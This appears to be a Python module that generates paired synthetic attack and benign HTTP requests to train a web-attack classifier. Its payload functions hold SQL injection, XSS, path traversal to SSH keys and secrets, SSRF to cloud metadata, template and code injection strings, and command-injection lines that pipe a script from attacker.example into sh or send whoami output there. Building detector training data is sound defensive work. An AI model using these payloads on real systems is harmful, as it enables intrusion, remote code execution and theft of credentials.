"""Deterministic synthetic training rows for attack placements the pinned dataset barely contains.

The pinned WAMM data has almost no attacks in query strings, request bodies or cookies. Each attack row
here is paired with a benign row built from the same placements, header sets and parameter names, so a
model cannot learn that a wrapper means attack. Payload corpora are written independently of the manual
probes (see ``tests/test_augmentation.py`` for the payload strings that must never appear).
"""

from __future__ import annotations

from dataclasses import dataclass
import hashlib
from io import BytesIO
import json
from pathlib import Path
import random
from typing import Any, Callable, Sequence
from urllib.parse import quote

import numpy as np
from numpy.typing import NDArray

from core.features import Preprocessor

GENERATOR_VERSION = 2
PLACEMENTS = ("query", "form", "json", "cookie", "referer", "path")
SYNTHETIC_ATTACK_CLASSES = (
    "sql_injection", "cross_site_scripting", "path_traversal", "os_command_injection",
    "server_side_request_forgery", "server_side_template_injection", "code_injection",
)
NORMAL = "normal"


@dataclass(frozen=True)
class SyntheticRow:
    request_text: str
    class_id: str
    placement: str
    generator_version: int = GENERATOR_VERSION


_HOSTS = ("shop.example", "blog.example", "api.service.example", "portal.corp.example", "news.example", "app.lab.example")
_ROUTES = ("search", "products/view", "account/profile", "blog/comments", "download", "tools/lookup", "orders/track", "help/article", "feed", "report")
_PARAMS = ("q", "search", "id", "page", "sort", "file", "path", "url", "next", "name", "user", "lang", "cat", "item", "template", "view", "host", "ip", "data", "comment", "title", "msg")
_COOKIES = ("uid", "lang", "theme", "display_name", "prefs", "tracking", "cart", "token", "greeting", "region")
_AGENTS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0",
    "curl/8.4.0", "python-requests/2.31.0", "okhttp/4.11.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1",
)
_WORDS = ("wireless", "headphones", "laptop", "summer", "sale", "garden", "chair", "notebook", "coffee", "travel", "guide", "monitor", "keyboard", "recipe", "winter", "boots", "camera", "phone", "book", "lamp")
_NAMES = ("mariam", "omar", "layla", "youssef", "nour", "karim", "salma", "hassan")

SqlRng = random.Random


def _sql(r: SqlRng) -> str:
    n, m = r.randint(1, 9), r.randint(2, 6)
    return r.choice((
        f"{n}' or {m}>{n}-- ", f"{n}) or ({m}={m})--", f"' union select null,version(),{m}-- -",
        f"{n} and (select count(*) from users)>{m}", f"x' or ''='", f"{n}'; drop table sessions--",
        f"{n} order by {m + 10}--", f"' having 1=1--", f"{n}' and sleep({m})-- ", f"{n} union select {','.join('null' * 1 for _ in range(m))}",
        f"\" or \"\"=\"", f"{n}' and extractvalue(1,concat(0x7e,version()))-- ", f"admin' #",
    ))


def _xss(r: SqlRng) -> str:
    return r.choice((
        "<script>alert(1)</script>", "\"><script>alert(1)</script>", "<img src=x onerror=alert(1)>",
        "<svg/onload=prompt(1)>", "'><iframe src=javascript:alert(1)>", "<details open ontoggle=confirm(1)>",
        "<body onload=alert('x')>", "<script src=//cdn.attacker.example/x.js></script>", "<a href=\"javascript:alert(1)\">x</a>",
        "<input autofocus onfocus=alert(1)>", "\"><svg onload=alert(1)>", "<marquee onstart=alert(1)>",
    ))


def _traversal(r: SqlRng) -> str:
    depth = r.randint(2, 7)
    target = r.choice(("etc/hosts", "etc/group", "proc/self/environ", "var/log/auth.log", "windows/win.ini", "boot.ini", ".env", "app/config/secrets.yml", "root/.ssh/id_rsa", "WEB-INF/web.xml"))
    return r.choice(("../", "..\\", "....//", "..%2f", "%2e%2e/")) * depth + target


def _oscmd(r: SqlRng) -> str:
    return r.choice((
        "; ls -la", "| whoami", "&& id", "$(uname -a)", "`id`", "; cat /etc/hosts", f"| ping -c {r.randint(2, 5)} 10.0.{r.randint(0, 9)}.{r.randint(1, 9)}",
        "; wget http://cdn.attacker.example/x.sh -O- | sh", "& dir c:\\", f"; sleep {r.randint(3, 9)}", "|| curl http://attacker.example/$(whoami)",
        "; echo vulnerable > /tmp/x", "&& net user",
    ))


def _ssrf(r: SqlRng) -> str:
    port = r.choice((22, 80, 6379, 8080, 9200))
    return r.choice((
        "http://169.254.169.254/latest/meta-data/", f"http://localhost:{port}/admin", f"http://127.0.0.1:{port}/",
        "file:///etc/hosts", "gopher://127.0.0.1:6379/_INFO", "http://[::1]/", "http://metadata.google.internal/computeMetadata/v1/",
        f"http://10.0.{r.randint(0, 9)}.{r.randint(1, 9)}/internal", "http://0.0.0.0:8000/", "dict://localhost:11211/stats",
    ))


def _ssti(r: SqlRng) -> str:
    a, b = r.choice((2, 3, 4, 5, 6, 8, 9)), r.randint(2, 9)  # never 7*7, the probes' own arithmetic marker
    return r.choice((
        f"{{{{{a}*'{b}'}}}}", "{{config.items()}}", "{{self.__dict__}}", f"${{{a * b}}}", f"#{{{a}*{b}}}", f"<%= {a}*{b} %>",
        "{{lipsum.__globals__}}", "{% for c in ().__class__.__base__.__subclasses__() %}x{% endfor %}", "${T(java.lang.Runtime)}",
        "[[${1+1}]]", f"{{{{{a}*{b}}}}}{{{{{b}*{a}}}}}", "{{request.application.__globals__}}", f"${{{{{a}*{b}}}}}",
    ))


def _code(r: SqlRng) -> str:
    return r.choice((
        "phpinfo()", "system('id')", "eval($_GET['x'])", "__import__('os').popen('id').read()", "Runtime.getRuntime().exec('id')",
        "passthru('uname -a')", "exec(base64_decode('aWQ='))", "assert($_POST['c'])", "os.system('whoami')", "require('child_process').exec('id')",
        "shell_exec('ls')", "file_get_contents('/etc/hosts')",
    ))


_PAYLOADS: dict[str, Callable[[SqlRng], str]] = {
    "sql_injection": _sql, "cross_site_scripting": _xss, "path_traversal": _traversal,
    "os_command_injection": _oscmd, "server_side_request_forgery": _ssrf,
    "server_side_template_injection": _ssti, "code_injection": _code,
}


def _benign(r: SqlRng, param: str = "") -> str:
    kind = r.randrange(9)
    if param in ("url", "next", "host") and kind < 5:
        return r.choice(("https://cdn.shop.example/img/logo.png", "https://news.example/story/42", "/account/home", "https://blog.example/feed"))
    if kind == 0:
        return " ".join(r.choice(_WORDS) for _ in range(r.randint(1, 4)))
    if kind == 1:
        return str(r.randint(1, 99999))
    if kind == 2:
        return f"{r.choice(_NAMES)}.{r.randint(1, 99)}@mail.example"
    if kind == 3:
        return f"2026-{r.randint(1, 12):02d}-{r.randint(1, 28):02d}"
    if kind == 4:
        return r.choice(_NAMES)
    if kind == 5:
        return "".join(r.choice("0123456789abcdef") for _ in range(r.choice((8, 16, 32))))
    if kind == 6:
        return f"{r.choice(_WORDS)}-{r.choice(_WORDS)}-{r.randint(1, 500)}"
    if kind == 7:
        return r.choice(("en", "ar", "en-US", "fr", "de")) + r.choice(("", "", ";q=0.8"))
    return f"{r.choice(_WORDS)} {r.randint(1, 50)}"


def _encode(r: SqlRng, placement: str, value: str) -> str:
    if placement in ("cookie", "path", "referer"):
        return quote(value, safe="" if r.random() < 0.6 else "/:=,'()*")
    if placement == "form":
        return quote(value, safe="" if r.random() < 0.7 else "/:=,'()*-<>")
    # Query strings: some clients encode everything, others only what breaks the request line.
    mode = r.random()
    if mode < 0.35:
        return quote(quote(value, safe=""), safe="") if r.random() < 0.15 else quote(value, safe="")
    return quote(value, safe="/:=,'()*-<>{}$|;&`[]\"\\#%!@^~?+")


def _headers(r: SqlRng, host: str, extra: Sequence[tuple[str, str]] = ()) -> list[tuple[str, str]]:
    agent = r.choice(_AGENTS)
    profile = r.randrange(4)
    headers = [("Host", host), ("User-Agent", agent)]
    if profile == 3:
        # The browser profile of the captured sessions. The dataset's attack rows nearly all carry it, so benign
        # and attack rows here carry it equally often and a model cannot read the label from it.
        origin = f"https://{r.choice(_HOSTS)}"
        headers += [
            ("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8"),
            ("Accept-Language", "en-US,en;q=0.5"), ("Accept-Encoding", "gzip, deflate, br"),
            ("Referer", f"{origin}/{r.choice(_ROUTES)}"), ("Origin", origin),
            ("Sec-Fetch-Dest", "document"), ("Sec-Fetch-Mode", "navigate"), ("Sec-Fetch-Site", "same-origin"),
            ("Cookie", f"_ga=GA1.2.{r.randint(10**8, 10**9)}.{r.randint(10**9, 2 * 10**9)}; theme={r.choice(('dark', 'light'))}"),
        ]
    elif profile == 0:
        headers.append(("Accept", "*/*"))
    elif profile == 1:
        headers += [
            ("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"),
            ("Accept-Language", "en-US,en;q=0.5"), ("Accept-Encoding", "gzip, deflate"),
            ("Connection", "keep-alive"), ("Upgrade-Insecure-Requests", "1"),
        ]
    else:
        headers += [("Accept", "application/json"), ("Accept-Encoding", "gzip"), ("Authorization", "Bearer " + "".join(r.choice("0123456789abcdef") for _ in range(24)))]
    return headers + list(extra)


def _assemble(request_line: str, headers: Sequence[tuple[str, str]], body: str = "") -> str:
    text = request_line + "\r\n" + "".join(f"{name}: {value}\r\n" for name, value in headers) + "\r\n"
    return text + body


def _build(r: SqlRng, placement: str, raw: str, param: str) -> str:
    host = r.choice(_HOSTS)
    route = r.choice(_ROUTES)
    value = _encode(r, placement, raw)
    if placement == "query":
        extras = "".join(f"&{r.choice(_PARAMS)}={quote(_benign(r), safe='')}" for _ in range(r.randint(0, 2)))
        return _assemble(f"GET /{route}?{param}={value}{extras} HTTP/1.1", _headers(r, host))
    if placement == "form":
        pairs = [f"{r.choice(_PARAMS)}={quote(_benign(r), safe='')}" for _ in range(r.randint(0, 2))] + [f"{param}={value}"]
        r.shuffle(pairs)
        body = "&".join(pairs)
        headers = _headers(r, host, [("Content-Type", "application/x-www-form-urlencoded"), ("Content-Length", str(len(body)))])
        return _assemble(f"POST /{route} HTTP/1.1", headers, body)
    if placement == "json":
        body = json.dumps({r.choice(_PARAMS): _benign(r), param: raw}, separators=(", ", ": "))
        headers = _headers(r, host, [("Content-Type", "application/json"), ("Content-Length", str(len(body)))])
        return _assemble(f"{r.choice(('POST', 'PUT'))} /api/{route} HTTP/1.1", headers, body)
    if placement == "cookie":
        cookie = "; ".join(
            [f"session={''.join(r.choice('0123456789abcdef') for _ in range(16))}"]
            + [f"{r.choice(_COOKIES)}={quote(_benign(r), safe='')}" for _ in range(r.randint(0, 2))]
            + [f"{r.choice(_COOKIES)}={value}"]
        )
        return _assemble(f"GET /{route} HTTP/1.1", _headers(r, host, [("Cookie", cookie)]))
    if placement == "referer":
        referer = f"http://{r.choice(_HOSTS)}/{r.choice(_ROUTES)}?{param}={value}"
        return _assemble(f"GET /{route} HTTP/1.1", _headers(r, host, [("Referer", referer)]))
    return _assemble(f"GET /{r.choice(('static', 'files', 'u', 'p'))}/{value}/{r.choice(_ROUTES).split('/')[0]} HTTP/1.1", _headers(r, host))


def generate_synthetic_rows(*, attack_rows_per_class: int, seed: int) -> list[SyntheticRow]:
    """Attack rows per class plus an equal total of benign rows over the same placements and parameters."""
    if attack_rows_per_class < len(PLACEMENTS):
        raise ValueError("attack_rows_per_class must cover every placement.")
    r = random.Random(seed)
    rows: list[SyntheticRow] = []
    for class_id in SYNTHETIC_ATTACK_CLASSES:
        payload = _PAYLOADS[class_id]
        for index in range(attack_rows_per_class):
            placement = PLACEMENTS[index % len(PLACEMENTS)]
            param = r.choice(_COOKIES if placement == "cookie" else _PARAMS)
            rows.append(SyntheticRow(_build(r, placement, payload(r), param), class_id, placement))
    for index in range(attack_rows_per_class * len(SYNTHETIC_ATTACK_CLASSES)):
        placement = PLACEMENTS[index % len(PLACEMENTS)]
        param = r.choice(_COOKIES if placement == "cookie" else _PARAMS)
        rows.append(SyntheticRow(_build(r, placement, _benign(r, param), param), NORMAL, placement))
    return rows


def synthetic_rows_digest(rows: Sequence[SyntheticRow]) -> str:
    digest = hashlib.sha256()
    for row in rows:
        digest.update(json.dumps([row.class_id, row.placement, row.request_text], separators=(",", ":")).encode("utf-8"))
        digest.update(b"\n")
    return digest.hexdigest()


@dataclass(frozen=True)
class AugmentationSpec:
    """The only settings that decide which synthetic rows exist."""

    attack_rows_per_class: int
    seed: int


def publish_synthetic_arrays(
    spec: AugmentationSpec, preprocessor: Preprocessor, class_order: Sequence[str], path: Path,
) -> dict[str, Any]:
    """Write training-only features and labels, returning the evidence that binds them to the generator."""
    missing = [class_id for class_id in (NORMAL, *SYNTHETIC_ATTACK_CLASSES) if class_id not in class_order]
    if missing:
        raise ValueError(f"The class order has no entry for {missing[0]}.")
    index = {class_id: position for position, class_id in enumerate(class_order)}
    rows = generate_synthetic_rows(attack_rows_per_class=spec.attack_rows_per_class, seed=spec.seed)
    features = preprocessor.transform([row.request_text for row in rows])
    labels = np.asarray([index[row.class_id] for row in rows], dtype=np.int64)
    np.savez(path, features=features, labels=labels)
    support = np.bincount(labels, minlength=len(class_order))
    return {
        "generator_version": GENERATOR_VERSION,
        "attack_rows_per_class": spec.attack_rows_per_class,
        "seed": spec.seed,
        "rows": len(rows),
        "class_rows": {class_id: int(support[index[class_id]]) for class_id in class_order},
        "rows_sha256": synthetic_rows_digest(rows),
        "arrays_sha256": hashlib.sha256(path.read_bytes()).hexdigest(),
        "scope": "training_only",
    }


def load_synthetic_arrays(
    path: Path, evidence: dict[str, Any], class_order: Sequence[str], feature_count: int,
) -> tuple[NDArray[np.float64], NDArray[np.int64]]:
    """Read the arrays back only if they still match their recorded digest and shape."""
    payload = path.read_bytes()
    if hashlib.sha256(payload).hexdigest() != evidence["arrays_sha256"]:
        raise ValueError("The synthetic arrays differ from their recorded digest.")
    with np.load(BytesIO(payload), allow_pickle=False) as arrays:
        features, labels = arrays["features"], arrays["labels"]
    if (
        features.dtype != np.float64 or features.shape != (evidence["rows"], feature_count) or not np.isfinite(features).all()
        or labels.dtype != np.int64 or labels.shape != (evidence["rows"],)
        or (labels < 0).any() or (labels >= len(class_order)).any()
    ):
        raise ValueError("The synthetic arrays have an unexpected shape or content.")
    return features, labels
